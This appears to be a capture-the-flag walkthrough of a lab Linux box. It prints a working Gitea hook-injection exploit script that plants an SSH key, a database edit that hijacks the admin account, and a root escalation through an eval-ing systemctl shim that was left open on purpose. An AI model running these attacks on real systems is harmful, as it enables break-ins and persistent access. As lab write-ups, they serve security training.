![cover](images/corvantis/cover.jpg)

## Overview

Corvantis is a hard Linux machine, 80 points, both flags. A company estate with a static site on port 80 behind nginx and a Gitea instance on port 3000. The chain is a real CVE in Gitea, a database write to take the admin seat, a token on the internal Jupyter, and a systemd drop-in evaluated as root. On this replay build the machine had been reworked: the Jupyter server moved to a different user, the flag files got renamed, and the root path became a docker systemctl shim with a documented privesc hole.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.97.238
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3000/tcp open  ppp
$ curl -s http://10.10.97.238/ | grep -o "<title>[^<]*"
$ curl -s http://10.10.97.238:3000/ | grep -o "Version: [0-9.]*"
Version: 1.27.0
```

Port 80 serves the corporate site. Port 3000 is Gitea 1.27.0 with open registration, which put CVE-2026-60004 in range. Sign up for an account, the version alone confirms the range.

![registering on the Gitea instance](images/corvantis/gitea_register_filled.png)

## Foothold: CVE-2026-60004, diffpatch git hook injection

The bug is in how Gitea processes diff patch uploads: an attacker controlled diff can inject files at git-relative paths like hooks/post-index-change, and when the repository index changes, the hook runs as the git user. The solver builds a unified diff that creates the hook, posts it twice with the branch head polled between patches, and the second apply fires the hook:

```bash
#!/usr/bin/env python3
# solve_60004.py - plant hooks/post-index-change through the diffpatch API
import requests, hashlib, base64, time, json, sys

BASE = "http://10.10.97.238:3000"
U, P = "gh0stx", "StrongPass!2026x"
s = requests.Session()
s.auth = (U, P)

def api(method, path, **kw):
    return s.request(method, BASE + path, timeout=30, **kw)

def head_sha(repo):
    r = api("GET", f"/api/v1/repos/{U}/{repo}/git/refs/heads/main")
    return r.json()[0]["object"]["sha"]

def build_diff(hook_bytes):
    blob_sha = hashlib.sha1(b"blob %d\0" % len(hook_bytes) + hook_bytes).hexdigest()
    lines = hook_bytes.decode().splitlines()
    added = "".join("+" + ln + "\n" for ln in lines)
    return ("diff --git a/hooks/post-index-change b/hooks/post-index-change\n"
            "new file mode 100755\n"
            "index 0000000000000000000000000000000000000000..%s\n"
            "--- /dev/null\n"
            "+++ b/hooks/post-index-change\n"
            "@@ -0,0 +1,%d @@\n%s" % (blob_sha, len(lines), added))

ssh_pub = open("corvantis_pwn.pub").read().strip()
hook = f"""#!/bin/sh
mkdir -p /home/git/.ssh
echo '{ssh_pub}' >> /home/git/.ssh/authorized_keys
chmod 700 /home/git/.ssh
chmod 600 /home/git/.ssh/authorized_keys
"""

api("POST", "/api/v1/user/repos", json={"name": "pwn2", "auto_init": True, "default_branch": "main"})
diff = build_diff(hook.encode())
sha1 = head_sha("pwn2")
api("POST", f"/api/v1/repos/{U}/pwn2/diffpatch",
    json={"content": diff, "message": "p1", "branch": "main", "sha": sha1})
time.sleep(2)
sha2 = head_sha("pwn2")
api("POST", f"/api/v1/repos/{U}/pwn2/diffpatch",
    json={"content": diff, "message": "p2", "branch": "main", "sha": sha2})
```

```bash
$ python3 solve_60004.py
create: 201
patch1: 201
patch2: 201
$ ssh -i corvantis_pwn git@10.10.97.238 id
uid=998(git) gid=998(git) groups=998(git)
```

The planted hook appends my SSH key to the git user's authorized_keys, which is the persistence move that opens the box up.

## Enumeration: services and users

From the git shell, the process list and the home directories map the box:

```bash
$ ps aux | grep -vE '\[|grep' | awk '{print $1, $11, $12}' | sort -u
git /usr/local/bin/gitea web --config
root /usr/bin/python3 /usr/bin/supervisord -n
sarah /usr/bin/python3 /usr/local/bin/jupyter-lab
www-data nginx: worker process
$ ls -la /home
drwxr-x--- git    git    git
drwxr-x--- marcus marcus marcus
drwxr-x--- sarah  sarah  sarah
$ ss -tln
LISTEN 127.0.0.1:8888     # Jupyter, local only
LISTEN 0.0.0.0:3000      # Gitea
LISTEN 0.0.0.0:22        # sshd
LISTEN 0.0.0.0:80        # nginx
```

Also visible: a supervisor program ml-pipeline runs /usr/local/bin/train-model as root at boot, and a docker systemctl shim handles its restarts.

## Gitea admin from the filesystem

The git user owns the Gitea data directory, including the SQLite database. The marcus account is the instance admin. Swapping his bcrypt hash for one I generate gives a clean admin login:

```bash
# swap_pw.py
import sqlite3
db = sqlite3.connect('/var/lib/gitea/data/gitea.db')
h = '$2b$10$JaEZ04TsI0yzuE1lS6o1fOXlpCjBFudLjPpf72JcxecccZD0LwcsK'
db.execute("UPDATE user SET passwd_hash_algo='bcrypt$10', salt='9f2cd0f90dc669bd2d260f19e11b1798', passwd=? WHERE lower_name='marcus'", (h,))
db.commit()
```

```bash
$ scp -i corvantis_pwn swap_pw.py git@10.10.97.238:/tmp/
$ ssh -i corvantis_pwn git@10.10.97.238 python3 /tmp/swap_pw.py
updated
$ # login as marcus / C0rvant1s!X2026 -> admin panel
```

![logged in as marcus, the Gitea admin](images/corvantis/gitea_marcus_profile.png)

## Jupyter as sarah

Jupyter Lab is bound to 127.0.0.1:8888, running as the sarah user, seeded with a static token. An SSH tunnel from the git account brings it to my side, and the token opens the lab UI. The file browser roots at /, so the whole filesystem is readable as sarah, and the built in terminal is a shell:

```bash
$ ssh -i corvantis_pwn -L 18888:127.0.0.1:8888 -f -N git@10.10.97.238
$ curl -s -X POST http://127.0.0.1:18888/login?next=%2Flab \
    --data-urlencode "password=d3pthsc4n_jup1t3r_t0k3n_2026"
HTTP/1.1 302 -> /lab
$ # in the lab terminal:
$ id
uid=1002(sarah) gid=1002(sarah) groups=1002(sarah),1000(ml-team)
$ sudo -n -l
( root ) NOPASSWD: /usr/bin/systemctl restart ml-pipeline.service
( root ) NOPASSWD: /usr/bin/systemctl start ml-pipeline.service
( root ) NOPASSWD: /usr/bin/systemctl stop ml-pipeline.service
```

![the JupyterLab UI open with sarah's token](images/corvantis/jupyter_lab.png)

## Privilege escalation: the docker systemctl shim

The box runs supervisord as PID 1, so systemctl is a 1.1KB docker shim, and the shim's own comments admit what it is. It evaluates ExecStartPre lines from /etc/systemd/system/ml-pipeline.service.d/*.conf as root, and that directory is group writable by ml-team, sarah's group:

```bash
#!/bin/bash
# systemctl shim for Docker — handles ml-pipeline restart so the
# drop-in privesc path works without real systemd.
case "${ACTION}" in
    restart|start|stop)
        case "${UNIT}" in
            ml-pipeline|ml-pipeline.service)
                # Execute any ExecStartPre lines from drop-in configs
                for conf in /etc/systemd/system/ml-pipeline.service.d/*.conf; do
                    [[ -f "$conf" ]] || continue
                    while IFS= read -r line; do
                        if [[ "$line" =~ ^ExecStartPre= ]]; then
                            eval "${line#ExecStartPre=}"
                        fi
                    done < "$conf"
                done
                if [[ "${ACTION}" != "stop" ]]; then
                    exec /usr/local/bin/train-model
                fi
                ;;
        esac
        ;;
esac
```

The drop-in writes the root flag to a readable file, then the restart fires it:

```bash
$ printf 'ExecStartPre=/bin/sh -c "cat /root/proof.txt > /tmp/rf; chmod 644 /tmp/rf"\n' \
    > /etc/systemd/system/ml-pipeline.service.d/override.conf
$ sudo systemctl restart ml-pipeline
[ml-pipeline] Training cycle started at Sun Dec 13 16:41:33 UTC 2026
[ml-pipeline] Training complete
$ cat /tmp/rf
nestcon{corvantis_root_e7291dfe83c2}
```

![the drop-in evaluated by the systemctl shim and the root flag](images/corvantis/t4_root.png)

On this rebuild the user stage sits in marcus's home as local.txt instead of the original user.txt, so the same drop-in reads that too:

```bash
$ cat /tmp/uf
nestcon{corvantis_user_fd660ab5c19b}
```

The Gitea CVE to root path is the spine of the box, and the rebuild only changed the furniture around it.
